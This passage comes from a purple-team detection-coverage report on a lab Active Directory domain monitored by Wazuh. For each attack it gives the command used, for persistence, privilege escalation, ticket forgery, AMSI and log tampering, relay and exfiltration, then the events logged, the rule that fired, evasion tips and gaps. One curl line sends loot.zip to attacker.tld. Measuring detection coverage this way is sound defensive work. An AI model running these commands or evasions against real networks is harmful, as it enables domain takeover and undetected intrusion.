**Wazuh:** **no rule on the Startup path.** `[NO-RULE]`
**Evasion:** the all-users path needs admin; the per-user path needs nothing.
**Gap:** no path-based rule for Startup folder writes.

### 5.5 New local user / domain user + DA
```powershell
net user evil P@ssw0rd123! /add
net localgroup Administrators evil /add
New-ADUser -Name evil -SamAccountName evil -AccountPassword (ConvertTo-SecureString 'P@ssw0rd123!' -AsPlainText -Force) -Enabled $true
Add-ADGroupMember -Identity "Domain Admins" -Members evil
```
**Windows side:** **4720** (created), **4732** (local group), **4728** (global group), **4724** (pwd reset), **Sysmon EID 1** for `net.exe`.
**Wazuh:** `100144` lvl 9 (new AD account) — **[M-DET]**, 7 alerts. `100140` lvl **14** (privileged group modified) — **[M-DET]**. `100170` lvl **16** (priv group via dir write) — **[M-DET]**. `100274` lvl 13 (membership removed) — **[M-DET]**.
**Evasion:** add to a **nested** group that is a member of Domain Admins → 4728 shows the intermediate group.
**Gap:** no rule resolving effective privilege through group nesting.

### 5.6 Service install (sc create)
```powershell
sc create Evil binPath= "C:\Temp\x.exe" start= auto
sc start Evil
```
**Windows side:** **7045**, **4697**, **Sysmon EID 13** services key.
**Wazuh:** `100195` — **[M-DET]**.
**Gap:** none.

### 5.7 WMI event subscription (fileless persistence)
```powershell
$f = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{Name='f';EventNameSpace='root\cimv2';QueryLanguage='WQL';Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"}
$c = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{Name='c';CommandLineTemplate='C:\Temp\x.exe'}
Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{Filter=$f;Consumer=$c}
```
**Windows side:** **Sysmon EID 19** (filter), **20** (consumer), **21** (binding) — measured shipping (26/5/6).
**Wazuh:** `100409` lvl 13 + `100410` lvl 13 + `100411` lvl 15 — **[M-DET]**, measured live in §15 (T2). All three fired on `Created` *and* `Deleted` within 3 minutes.
**Evasion:** the telemetry and rules are both present, so there is no telemetry-free variant. Only the `Operation` field distinguishes setup from teardown.
**Gap:** none. **This verdict was previously recorded as `[NO-RULE]` and was wrong** — I had enumerated only rules `100100–100399` and missed the `100400–100413` hardening ruleset in `local_rules_hardening.xml`. Corrected 2026-12-02.

### 5.8 COM hijacking
```powershell
New-Item -Path "HKCU:\Software\Classes\CLSID\{<CLSID>}\InprocServer32" -Value C:\Temp\evil.dll
```
**Windows side:** **Sysmon EID 13** (HKCU Classes\CLSID write); **EID 7** (image load) of the hijacked DLL.
**Wazuh:** **no rule.** `[NO-RULE]`
**Evasion:** HKCU is user-writable — no admin, no service event.
**Gap:** BLIND. Campaign Battery 5 ran a COM hijack and produced **no alert**.

### 5.9 DLL search-order hijacking / 5.10 AppInit_DLLs
```powershell
# search order: drop a same-named DLL beside a privileged exe
copy evil.dll "C:\Program Files\App\version.dll"
# AppInit
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs /d C:\Temp\evil.dll
```
**Windows side:** **Sysmon EID 7** (image loaded, unsigned DLL), **EID 11** drop, **EID 13** AppInit write.
**Wazuh:** `100196` lvl 13 covers Winlogon/IFEO, not AppInit specifically. **[RULE]** partial.
**Gap:** EID 7 ships 10,683 events but **no rule keys on unsigned module load** — the single most reusable telemetry gap here.

### 5.11 IFEO debugger hijack
```powershell
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\utilman.exe" /v Debugger /d C:\Temp\x.exe
```
**Windows side:** **Sysmon EID 13** (IFEO key), **EID 1** when triggered.
**Wazuh:** `100196` lvl 13 — **[RULE]**.
**Gap:** none.

### 5.12 Netsh helper / 5.13 Time provider DLL
```powershell
netsh add helper C:\Temp\evil.dll
reg add "HKLM\SYSTEM\CurrentControlSet\Services\W32Time\TimeProviders\Evil" /v DllName /d C:\Temp\evil.dll
```
**Windows side:** **Sysmon EID 13** registry; **EID 7** load into `svchost.exe`.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** both are persistence-in-a-system-service with zero coverage.

### 5.14 Screensaver hijack
```powershell
reg add "HKCU\Control Panel\Desktop" /v SCRNSAVE.EXE /d C:\Temp\x.scr
reg add "HKCU\Control Panel\Desktop" /v ScreenSaveActive /d 1
```
**Windows side:** **Sysmon EID 13**.
**Wazuh:** **no rule.** `[NO-RULE]`

### 5.15 GPO logon/boot scripts
```powershell
New-GPO -Name Evil | New-GPLink -Target "OU=Servers,DC=sevenkingdoms,DC=local"
# then write \\sevenkingdoms.local\SYSVOL\...\scripts\startup\evil.bat
```
**Windows side:** **5136** (GPO object modified), **4663** (SYSVOL script write — **needs object auditing**), **Sysmon EID 11** on SYSVOL.
**Wazuh:** `100171` lvl 12 (GPO object modified) `[RULE]`. `100126` lvl 12 (GPO/SYSVOL content modified via syscheck) `[RULE]`.
**Evasion:** our campaign's GPO edit was scored by the **generic** `100170` — wrong attribution (measured).
**Gap:** attribution, not coverage. `100171` should have matched but did not.

### 5.16 Silver Ticket
```bash
ticketer.py -nthash <svc-NThash> -domain-sid <SID> -domain sevenkingdoms.local -spn cifs/kingslanding.sevenkingdoms.local Administrator
```
**Windows side:** **4624** + **4769**-less service access; **no 4768** (no TGT requested). A 4624 for a service with no preceding AS-REQ is the tell.
**Wazuh:** **no rule.** `[NO-RULE]`
**Evasion:** Silver Tickets are invisible at the DC (service tickets are encrypted with the service key; the DC never sees them for non-PAC-validation services).
**Gap:** BY DESIGN — only endpoint-side PAC validation or 4624-without-4768 correlation detects it.

### 5.17 Golden Ticket
```powershell
mimikatz.exe "kerberos::golden /user:evil /domain:sevenkingdoms.local /sid:<SID> /krbtgt:<hash> /ptt"
```
**Windows side:** **4624** with `TicketOptions 0x40810000` anomalies; **4769** with an unusual `ticketOptions`; **no 4768**.
**Wazuh:** `100344` lvl 12 (AES ST for krbtgt) — **[RULE]**. No Golden-Ticket-specific rule.
**Evasion:** valid krbtgt hash → the TGT is genuine. Only lifetime/option anomalies betray it.
**Gap:** no rule on `TicketOptions` anomalies or TGT lifetime.

### 5.18 Skeleton Key
```powershell
mimikatz.exe "privilege::debug" "misc::skeleton" "exit"
```
**Windows side:** **4611** (trusted logon process registered) — but only after `Audit Security System Extension`, which is **No Auditing** here (measured: not in the enabled list).
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND. Requires `auditpol /set /subcategory:"Security System Extension" /success:enable`.

### 5.19 AdminSDHolder / 5.20 ACL abuse
```powershell
# AdminSDHolder
dsacls "CN=AdminSDHolder,CN=System,DC=sevenkingdoms,DC=local" /G "SEVENKINGDOMS\evil:GA"
# WriteDACL on a user
Add-ADPermission -Identity victim -User evil -AccessRights WriteDacl
```
**Windows side:** **5136** (object modified) on AdminSDHolder / the target object; **4662** (control access).
**Wazuh:** `100266` lvl 16 (AdminSDHolder modified) — **[RULE]**. `100267` lvl 15 (ACL on privileged object) `[RULE]`. `100120` lvl 12 (AD object modified, ACL abuse) — **[M-DET]**, 26 alerts. `100301` lvl 15 — **[M-DET]**.
**Evasion:** modify ACLs via `ADSI` from a machine account.
**Gap:** none material.

---

## 6. PRIVILEGE ESCALATION

### 6.1 Token impersonation / SeImpersonate
```bash
PrintSpoofer.exe -i -c cmd
JuicyPotato.exe -l 1337 -p cmd.exe -t * -c "{CLSID}"
RoguePotato.exe -r <attacker> -e "cmd.exe" -l 9999
```
**Windows side:** **Sysmon EID 1** with `parentProcessName` a service (`spoolsv.exe` for PrintSpoofer); **4672** (special privileges) on the new token.
**Wazuh:** `100148` lvl 9 (special privileges assigned) — **[M-DET]**, but 2,052 alerts and it is **dominated by normal admin logons** (ai_verdict: 673/674 FP in one window).
**Evasion:** PrintSpoofer via `spoolsv.exe` parent is the most signatured; `RoguePotato` with a custom pipe is quieter.
**Gap:** no rule on `spoolsv.exe` → child process. EID 1 ships (2,059 events) but parent-child chains are not alerted.

### 6.2 AlwaysInstallElevated
```powershell
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msiexec /quiet /qn /i C:\Temp\evil.msi
```
**Windows side:** **Sysmon EID 1** `msiexec.exe` from a non-admin parent; **EID 11** for the MSI.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** no rule on the `AlwaysInstallElevated` registry state or non-admin `msiexec`.

### 6.3 Unquoted service path / 6.4 weak binary ACL
```bash
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
icacls "C:\Program Files\Vuln\svc.exe"
copy evil.exe "C:\Program Files\Vuln\svc.exe"
```
**Windows side:** **Sysmon EID 11** (binary replaced), **EID 1** on service start; **7045/7036** if reinstalled.
**Wazuh:** **no rule on service binary modification.** `[NO-RULE]`
**Gap:** file integrity monitoring (`syscheck`) covers `C:\Program Files` only if configured — `100126` fired for SYSVOL but not for service binaries.

### 6.5 UAC bypass — fodhelper / sdclt / cmstp / eventvwr
```powershell
# fodhelper
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Temp\x.exe"
New-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value ""
Start-Process fodhelper.exe
```
**Windows side:** **Sysmon EID 13** (HKCU ms-settings key), **EID 1** for `fodhelper.exe`.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** HKCU `ms-settings\Shell\Open\command` is a well-known UAC path with zero coverage.

### 6.6 PrintNightmare (CVE-2021-1675/34527)
```bash
impacket-rpcdump @192.168.56.10 | grep -i spoolsv
# exploit via a malicious DLL in a UNC path
```
**Windows side:** **808** (spooler printing) / **316** (print service) in `Microsoft-Windows-PrintService/Admin`; **Sysmon EID 7** for a DLL loaded by `spoolsv.exe` from a UNC path.
**Wazuh:** `100280` lvl 15 "spoolsv loaded a DLL from a remote or user-writable path" — **[RULE]**. `100281` lvl 14 (print driver written) `[RULE]`.
**Gap:** depends on EID 7 consuming the *path*, which ships. Likely covered.

### 6.7 noPac (CVE-2021-42278/42287)
```bash
# rename a machine account and request a TGS as the DC
addcomputer.py -computer-name 'EVIL$' -computer-pass 'P@ssw0rd123!' sevenkingdoms.local/vagrant:vagrant -dc-ip 192.168.56.10
renameMachine.py -current-name 'EVIL$' -new-name 'kingslanding' ...
getST.py -spn cifs/kingslanding.sevenkingdoms.local ...
```
**Windows side:** **4741** (computer created), **4781** (account renamed — **note: 4781 was NOT in the shipped set**), **4769** for a DC-name SPN.
**Wazuh:** `100264` lvl 10 (machine account created / MAQ abuse) — **[M-DET]**. `100265` lvl 12 (computer by machine account) `[RULE]`. **No rule on 4781 rename.**
**Evasion:** the rename is the critical step and **4781 is not audited** (measured: absent).
**Gap:** BLIND on the rename. Enable `Audit User Account Management` for 4781 (it is S+F here, so 4781 should log — its absence needs investigation).

### 6.8 PetitPotam / PrinterBug / DFSCoerce
```bash
python3 PetitPotam.py <attacker-listener> 192.168.56.10
python3 printerbug.py sevenkingdoms.local/vagrant:vagrant@192.168.56.10 <attacker>
python3 dfscoerce.py -u vagrant -p vagrant -d sevenkingdoms.local <attacker> 192.168.56.10
```
**Windows side:** **Sysmon EID 3** (outbound to attacker:445), **EID 17/18** (EFSRPC/`lsarpc` pipe); no authentication event by itself.
**Wazuh:** **no rule on coercion.** `[NO-RULE]`
**Gap:** BLIND. The only artifact is an outbound SMB from a DC — `100207` (C2 outbound) might catch it **[RULE]** if the destination is not allowlisted, but DC→attacker:445 is not filtered.

### 6.9 Zerologon (CVE-2020-1472)
```bash
python3 zerologon_tester.py kingslanding 192.168.56.10
```
**Windows side:** **4742** (computer account changed), **5805**, and a burst of Netlogon failures — **5805/5827 are No Auditing here**.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND. Patched on 2019 by default, but the *attempt* is also invisible.

---

## 7. DOMAIN DOMINANCE

### 7.1 DCShadow
```powershell
mimikatz.exe "lsadump::dcshadow /object:CN=evil,CN=Users,DC=sevenkingdoms,DC=local /attribute:userAccountControl /value:..." "lsadump::dcshadow /push"
```
**Windows side:** **4742/5136** replication, **DRSUAPI**; a rogue DC registers via **4928/4929** (needs Directory Service auditing — S+F here).
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND on 4928/4929 rogue-DC registration.

### 7.2 GPP credential harvesting
```bash
crackmapexec smb 192.168.56.10 -u vagrant -p vagrant -M gpp_password
gpp-decrypt <cpassword>
```
**Windows side:** **5145** (file read of `Groups.xml`) — 5145 **not shipped** (measured: absent). **4663** only with object auditing.
**Wazuh:** `100126` covers SYSVOL *modification*, not reads. **No rule on read.** `[NO-RULE]`
**Gap:** BLIND on GPP reads. 5145 is not collected.

### 7.3 RBCD / delegation / S4U
```bash
rbcd.py -delegate-from 'EVIL$' -delegate-to 'kingslanding$' -action write -dc-ip 192.168.56.10 sevenkingdoms.local/Administrator:'8dCT-<REDACTED>'
getST.py -spn cifs/kingslanding.sevenkingdoms.local -impersonate Administrator sevenkingdoms.local/'EVIL$':'P@ssw0rd123!'
```
**Windows side:** **5136** on `msDS-AllowedToActOnBehalfOfOtherIdentity`; **4769** with `transitedServices` set (S4U2Proxy tell).
**Wazuh:** `100303` lvl 13 (RBCD delegation written) — **[RULE]**. `100174` lvl 13 (delegation configured) `[RULE]`. Our campaign wrote RBCD and **did not alert** on the specific rule (it scored under generic `100170`).
**Gap:** attribution. `100303` exists but did not fire where it should have.

### 7.4 LAPS / gMSA / SID history
```powershell
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select Name,ms-Mcs-AdmPwd
Get-ADServiceAccount -Filter * -Properties msDS-ManagedPassword
mimikatz.exe "sid::patch" "sid::add /sam:evil /new:<DA-SID>"
```
**Windows side:** **4662** (read of LAPS attribute), **5136** (sIDHistory write).
**Wazuh:** `100270` lvl 14 (LAPS password read) — **[RULE]**. `100262`/`100263` (SID history) — **[RULE]**.
**Gap:** LAPS requires per-attribute SACL; **SAM/DS object auditing is S+F but attribute-level may not be set**. Unverified.

### 7.5 Trust abuse / cross-forest
```bash
# enumerate trusts
nltest /domain_trusts /all_trusts
# inter-realm TGT via trust key
ticketer.py -nthash <trust-key> -domain north.sevenkingdoms.local ...
```
**Windows side:** **4624 type 3** inter-domain; **4769** for `krbtgt/NORTH.SEVENKINGDOMS.LOCAL`.
**Wazuh:** `100180` lvl 6 (nltest recon) — **[M-DET]**, 16 alerts. No inter-realm ticket rule.
**Gap:** no rule on cross-domain `krbtgt` service tickets.

---

## 8. COLLECTION & EXFILTRATION

### 8.1 File search / 8.2 SYSVOL browsing / 8.3 ShareFinder
```bash
crackmapexec smb 192.168.56.10 -u vagrant -p vagrant --shares
findstr /si password *.txt *.xml *.ini
Get-ChildItem -Path \\sevenkingdoms.local\SYSVOL -Recurse -Include *.xml,*.bat
```
**Windows side:** **5140** (529 ship), **5145** (NOT shipped), **4663** (52 ship — only for objects with SACL).
**Wazuh:** `100131` — **measured dead (0 fires)**. `100200` lvl 8 (admin share accessed) `[RULE]`.
**Gap:** the only share rule does not work. SYSVOL/NETLOGON browsing is effectively unmonitored.

### 8.4 Interesting-file hunting
```powershell
Get-ChildItem C:\ -Recurse -Include *pass*,*cred*,*.kdbx,*.pfx,id_rsa 2>$null
```
**Windows side:** **Sysmon EID 11** only for file *creation*, not reads. Reads need 4663+SACL.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND — mass file reads are not logged by default.

### 8.5 Screenshot capture
```powershell
Add-Type -AssemblyName System.Windows.Forms,System.Drawing
$b = New-Object Drawing.Bitmap([Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, ...)
```
**Windows side:** **4104** (script block — ON).
**Wazuh:** `100206` lvl 7 — **[RULE]**.
**Gap:** a compiled screenshot binary bypasses 4104.

### 8.6 DNS exfiltration
```bash
dnscat2-server sevenkingdoms.local
# client on target
dnscat2-v0.07-client-win32.exe --dns domain=sevenkingdoms.local
```
**Windows side:** **Sysmon EID 22** (DNS query — 272 ship) with long/high-entropy names; **EID 3** to resolver.
**Wazuh:** `100208` lvl 10 (possible DNS tunnelling — long encoded query) — **[RULE]**. `100152` lvl 8 (suspicious TLD) `[RULE]`. `100236` lvl 8 (script payload) — **[M-DET]**.
**Evasion:** keep labels under 30 chars and use a **legitimate** parent domain.
**Gap:** `100208` is regex-on-length; chunked exfil evades it.

### 8.7 ICMP tunneling
```bash
# attacker
ptunnel -x password
# target (Windows)
icmpsh.exe -t 192.168.56.3
```
**Windows side:** **nothing.** ICMP is not logged by Sysmon or Security.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND. Requires network sensor.

### 8.8 HTTPS C2
```bash
# Cobalt Strike-style malleable profile over 443
```
**Windows side:** **Sysmon EID 3** (dest:443), **EID 22** (beacon DNS).
**Wazuh:** `100207` lvl 8 (outbound to IP:port) — **[RULE]**. `100209` lvl 9 (tunnelling tool executed) `[RULE]`.
**Evasion:** domain-fronting + jitter; **EID 3 has no destination allowlist** so it is all noise.
**Gap:** no beaconing-interval detection.

### 8.9 SMB exfil / 8.10 cloud upload / 8.11 steganography
```bash
smbclient //192.168.56.3/share -c 'put loot.zip'
curl -X PUT --data-binary @loot.zip https://attacker.tld/u
steghide embed -cf cover.jpg -ef loot.zip
```
**Windows side:** **5145** (not shipped), **Sysmon EID 3** to 445/443, **EID 11** for `loot.zip`.
**Wazuh:** `100210` lvl 11 (file upload to remote host) `[RULE]`. `100204` lvl 8 (data archived before exfil) `[RULE]`. `100205` lvl 9 (bulk copy) `[RULE]`.
**Gap:** no rule on archive-then-send correlation; steganography is undetectable here.

---

## 9. DEFENSE EVASION

### 9.1 Disable Defender
```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
Set-MpPreference -DisableIOAVProtection $true
```
**Windows side:** **5001** (real-time protection disabled), **5007** (config changed), **Sysmon EID 1** for `powershell.exe`.
**Wazuh:** `100316` lvl 10 (defence-evasion script) — **[M-DET]**, 41 alerts. `100153` lvl 12 `[RULE]`. Stock `62152` lvl 5.
**Gap:** none.

### 9.2 Defender exclusion abuse
```powershell
Add-MpPreference -ExclusionPath C:\Temp
Add-MpPreference -ExclusionExtension .exe
```
**Windows side:** **5007** (config changed).
**Wazuh:** `100316` — **[M-DET]**.
**Gap:** exclusion *additions* are not separately weighted; they are high-signal but low severity.

### 9.3 ETW patching
```powershell
# patch EtwEventWrite to return immediately
$ntdll = [Win32]::LoadLibrary("ntdll.dll"); ... # or EtwTiFault
```
**Windows side:** **nothing by design** — that is the point.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND. Requires a kernel driver or memory-integrity check.

### 9.4 AMSI bypass
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```
**Windows side:** **4104** (script block — ON) shows the AmsiUtils string; **Sysmon EID 1**.
**Wazuh:** `100217` lvl 14 (AMSI bypass in script block) — **[RULE]**. `100312` lvl 13 — **[RULE]**.
**Gap:** a **compiled** AMSI patch produces no 4104.

### 9.5 PowerShell downgrade
```powershell
powershell -Version 2 -Command "..."
```
**Windows side:** **Sysmon EID 1** with `-Version 2` in the command line; **no 4104** from v2.
**Wazuh:** `100187` lvl 11 (encoded PowerShell) — **[M-DET]** when `-enc`; no rule on `-Version 2`.
**Gap:** downgrade kills ScriptBlock logging entirely and is not alerted.

### 9.6 Clear logs
```powershell
wevtutil cl Security
wevtutil cl Microsoft-Windows-Sysmon/Operational
wevtutil cl Microsoft-Windows-PowerShell/Operational
```
**Windows side:** **1102** (Security cleared — 4 ship), **104** (other logs cleared), **Sysmon EID 1** for `wevtutil.exe`.
**Wazuh:** `100400` lvl 13, `100401` lvl 11, `100406` lvl 12 (`wevtutil` log clear), `100405` lvl 14 (channel disabled) — all **[M-DET]**, each has fired (2/2/8/12 alerts respectively). `100142` lvl 16 and `100330` lvl 16 also exist. In our campaign window only stock `63103` lvl **5** fired, and `100400`/`100401` fired twice each — so coverage exists but severity attribution was weaker than designed.
**Evasion:** `wevtutil` is covered; **`Clear-EventLog`** and direct ETW `EvtClearLog` do not produce 1102 through the same path in all cases.
**Gap:** attribution, not coverage. The high-severity hardening rules exist — I originally reported this as a blind spot and was wrong.

### 9.7 USN journal / timestomping / ADS
```powershell
fsutil usn deletejournal /D C:
Set-ItemProperty C:\Temp\x.exe -Name CreationTime -Value "01/01/2020"
type evil.exe > C:\Temp\cover.txt:evil.exe
```
**Windows side:** **Sysmon EID 2** (file time changed — 455 ship), **EID 15** (ADS created — 19 ship), **EID 1** for `fsutil`.
**Wazuh:** `100218` lvl 11 (timestomping) — **[M-DET]**, but 1,254 alerts and **94–360 FP** from the Wazuh agent rewriting its own files. No rule on EID 15 (ADS).
**Gap:** ADS creation is unparsed telemetry. `100218` needs an image allowlist.

### 9.8 Masquerading / PPID spoofing
```powershell
copy C:\Windows\System32\cmd.exe C:\Temp\svchost.exe
# PPID spoof via CreateProcess with STARTUPINFOEX
```
**Windows side:** **Sysmon EID 1** (`Image` is `svchost.exe` but `OriginalFileName`/path mismatch; `ParentImage` mismatch).
**Wazuh:** `100236` lvl 8 (script payload created) — **[M-DET]**. **No rule on image-path/original-name mismatch.**
**Gap:** EID 1 ships 2,059 events; `OriginalFileName` is in the event but **nothing compares it to `Image`**. High-value gap.

### 9.9 DLL unhooking / direct syscalls / Heaven's Gate / signature stripping
```powershell
# unhook: reload ntdll from disk into the process
# direct syscalls: SysWhispers-generated stubs
# binary padding: append 100MB of nulls; strip Authenticode
```
**Windows side:** **`Sysmon EID 7`** for ntdll reload (if module logging by path); direct syscalls → **no userland event**; padding → **EID 11** only.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND. EID 7 (10,683 events) is the only hook and nothing consumes it.

### 9.10 Wazuh agent tampering
```powershell
net stop WazuhSvc
sc config WazuhSvc start= disabled
sc delete WazuhSvc
# config tamper if reachable:
# notepad C:\Program Files (x86)\ossec-agent\ossec.conf
```
**Windows side:** **7036** (service state — 185 ship), **7040** (start type change — **NOT shipped**), **4697** if reinstalled, **Sysmon EID 1** for `net`/`sc`.
**Wazuh:** `100218` fired on the agent's own file rewrites — **[M-DET]** but as noise. **No rule on the agent service being stopped.**
**Gap:** **critical.** Stopping the agent produces `7036` with **no rule**. Measured: a 148-second agent outage produced **zero manager-side alerts**. `504` (agent disconnected) never fired; `503` (agent started) fired only on reconnect.

---

## 10. NETWORK ATTACKS

### 10.1 LLMNR/NBT-NS poisoning
```bash
sudo responder -I eth0 -wrv
```
**Windows side:** **Sysmon EID 22** (DNS/LLMNR query) — 272 ship.
**Wazuh:** `100231` lvl 13 — **[M-DET]**, 109 alerts. But **9 minutes of activity in 2 hours**; the rule is burst-limited, not continuous.
**Gap:** low-and-slow responder use emits one EID 22 per lookup with no alert.

### 10.2 NTLM relay
```bash
impacket-ntlmrelayx -tf targets.txt -smb2support
impacket-ntlmrelayx -t ldap://192.168.56.10 --escalate-user vagrant
```
**Windows side:** **4624 type 3** NTLM on the *target*; **4625** on failures; **Sysmon EID 3**.
**Wazuh:** `100147`/`100201` (NTLM bursts) `[RULE]`. `100184` — **[M-DET]** but noise-dominated.
**Evasion:** a single relay = one 4624.
**Gap:** no correlation of "NTLM logon with no corresponding 4776 on the source".

### 10.3 IPv6 MITM (mitm6)
```bash
sudo mitm6 -d sevenkingdoms.local
sudo impacket-ntlmrelayx -6 -wh attacker.tld -t ldaps://192.168.56.10 --add-computer
```
**Windows side:** **Sysmon EID 22** (AAAA/DHCPv6 DNS), **4624** NTLM over LDAPS.
**Wazuh:** **no rule on DHCPv6/RA.** `[NO-RULE]`
**Gap:** BLIND. IPv6 is enabled by default on these DCs.

### 10.4 ARP spoofing / 10.5 SMB signing / 10.6 LDAP signing
```bash
sudo arpspoof -i eth0 -t 192.168.56.10 192.168.56.3
crackmapexec smb 192.168.56.10 --gen-relay-list relay.txt
```
**Windows side:** ARP → **nothing**. SMB signing status → `nmap --script smb2-security-mode`.
**Wazuh:** **no rule.** `[NO-RULE]`
**Gap:** BLIND at host level.

### 10.7 Coercion → 10.8 relay to ADCS (ESC8)
```bash
python3 PetitPotam.py 192.168.56.3 192.168.56.10
impacket-ntlmrelayx -t http://192.168.56.10/certsrv/certfnsh.asp -smb2support --adcs
```
**Windows side:** **Sysmon EID 3** outbound; **4886/4887** (certificate request/issued) only if ADCS exists.
**Wazuh:** **no rule on coercion.** ESC8 requires ADCS — **not installed** (measured: 0 CA objects).
**Gap:** moot here, but coercion itself is blind.

---

## 11. ADCS

**ADCS is NOT deployed in this estate** — measured: `ADCS-Cert-Authority` not installed, **0 CA objects** under `CN=Certification Authorities`. Therefore ESC1–ESC8 and CA-key theft are **not testable here**. The `100123`/`100124`/`100127` rules exist but can never fire.

---

## 12. WIRELESS / PHYSICAL

**Not applicable.** All three targets are wired vSphere VMs on `192.168.56.0/24` with no wireless adapter. Evil-twin, WPA2 capture, and rogue RADIUS have no target in this lab.

---

## 13. MASTER SCORECARD

### 13.1 Detected (measured)

| Attack | Tool | Windows EID | Wazuh Rule | Lvl |
|---|---|---|---|---|
| AS-REP roast | GetNPUsers | 4768 `preAuthType 0` | **100103** | 12 |
| DCSync | secretsdump | 4662 replication GUIDs | **100102** | 14 |
| LSASS access | procdump/comsvcs | Sysmon 10 | **100197** | 16 |
| SAM/SEC hive dump | `reg save` | Sysmon 1/11 | **100199** | 13 |
| LDAP expensive search | ldapsearch/BloodHound | 1644 | **100353** | 8 |
| LDAP flood | — | 1644 burst | **100354** | 13 |
| Password spray | crackmapexec | 4625 | **100374** | 13 |
| RID cycling | lookupsid | 4625/4776 | **100372** | 6 |
| Service install | psexec/sc create | 7045/4697 | **100195** | 11 |
| Scheduled task | atexec/schtasks | 4698 | **100192/100193** | 9–10 |
| Run key | reg add | Sysmon 13 | **100194** | 11 |
| User creation | New-ADUser | 4720 | **100144** | 9 |
| DA group add | Add-ADGroupMember | 4728 | **100140** | 14 |
| Priv group (dir write) | — | 5136 | **100170** | 16 |
| Machine account | addcomputer | 4741 | **100264** | 10 |
| UAC modified | — | 4738 | **100172** | 12 |
| Audit policy change | auditpol | 4719 | **100143** | 12 |
| Defender disabled | Set-MpPreference | 5001/5007 | **100316** | 10 |
| Timestomping | Set-ItemProperty | Sysmon 2 | **100218** | 11 (noisy) |
| Encoded PowerShell | -enc | 4104 | **100187** | 11 |
| PS download cradle | IEX | 4104 | **100313** | 11 |
| PS cred tooling | — | 4104 | **100314** | 14 |
| mshta/rundll32/WMIC | LOLBins | Sysmon 1 | **100151** | 10 |
| LLMNR poison | Responder | Sysmon 22 | **100231** | 13 |
| Double-extension | — | Sysmon 11 | **100240** | 14 |
| ACL abuse | dsacls | 5136/4662 | **100120/100301** | 12–15 |

### 13.2 Not detected (measured)

| Attack | Windows EID | Why |
|---|---|---|
| **Kerberoast (AES)** | 4769 `0x12` | `100101` matches **RC4 only** — never fires |
| Kerberoast (RC4) | 4769 `0x17` | `100101` exists but **never fired** in test |
| Share/SYSVOL access | 5140/5145 | `100131` **fires 0 times** — dead rule |
| Teams/vendor masquerade | Sysmon 1/11 | 113 events, **0 alerts name Teams** |
| Reverse SSH tunnel | 4688 `ssh.exe` | `100390` never fired |
| Security log clear | 1102 | only stock **lvl 5** fired, not the lvl-16 rules |
| WMIC process create | 4688 | only stock `67027` lvl 3 |

### 13.3 Blind spots (no telemetry or no rule)

| Attack | Missing piece |
|---|---|
| COM hijacking | Sysmon 13 ships, no CLSID rule |
| AppInit / Netsh helper / Time provider | Sysmon 13 ships, no rule |
| Startup folder | Sysmon 11 ships, no path rule |
| DCOM lateral (MMC20/ShellWindows) | no rule on DCOM CLSIDs |
| Named pipe lateral | Sysmon **17/18 ship (320/4,947)**, no rule |
| UAC bypass (fodhelper etc.) | Sysmon 13 ships, no HKCU ms-settings rule |
| Silver/Golden ticket | needs 4624-without-4768 correlation |
| Skeleton Key | **4611 not audited** (Security System Extension off) |
| DCShadow | needs 4928/4929 |
| Coercion (PetitPotam/PrinterBug/DFSCoerce) | no rule on DC→host SMB from lsarpc/efsrpc |
| DNS zone transfer | no DNS Server channel collected |
| ICMP tunnel | no host telemetry at all |
| ARP spoof | no host telemetry |
| GPP credential read | **5145 not shipped**, no read rule |
| Mass file read | no 4663 SACL on data files |
| Browser credential theft | no `Login Data` access rule |
| DPAPI master key | no Protect-folder rule |
| Agent stop/disable | no rule on 7036 for `WazuhSvc` (`100402` covers logging service only) |
| noPac rename | **4781 not observed** in archives |
| Zerologon | 5805/5827 not audited |
| ADCS ESC1-ESC8 | **ADCS not installed** |
| Wireless | not applicable |

> **Removed from this table after live testing (2026-12-02):** WMI event subscription
> (detected by `100409`/`100410`/`100411`), log clearing (`100400`/`100401`/`100406`),
> ETW tampering (`100404`/`100408`/`100413`), audit-policy enumeration (`100407`).
> All four were wrongly listed here because I omitted the `100400–100413` ruleset.

---

## 14. PRIORITISED REMEDIATION

Ranked by detection value per unit of effort, based on the measurements above.

| # | Gap | Fix | Effort | Status |
|---|---|---|---|---|
| 1 | Kerberoast AES-only | Add `100101` variant matching `ticketEncryptionType 0x12` with `serviceName != krbtgt` | Low | **confirmed by test T3** — 14 AES 4769, zero `100101` |
| 2 | `100353` noise (987/h) | Gate to `frequency=200 timeframe=300`, drop `100354` to 2/900 | Low | not deployed |
| 3 | ~~WMI persistence~~ | ~~Alert on Sysmon 19/20/21~~ | — | **ALREADY COVERED** by `100409`/`100410`/`100411` — removed |
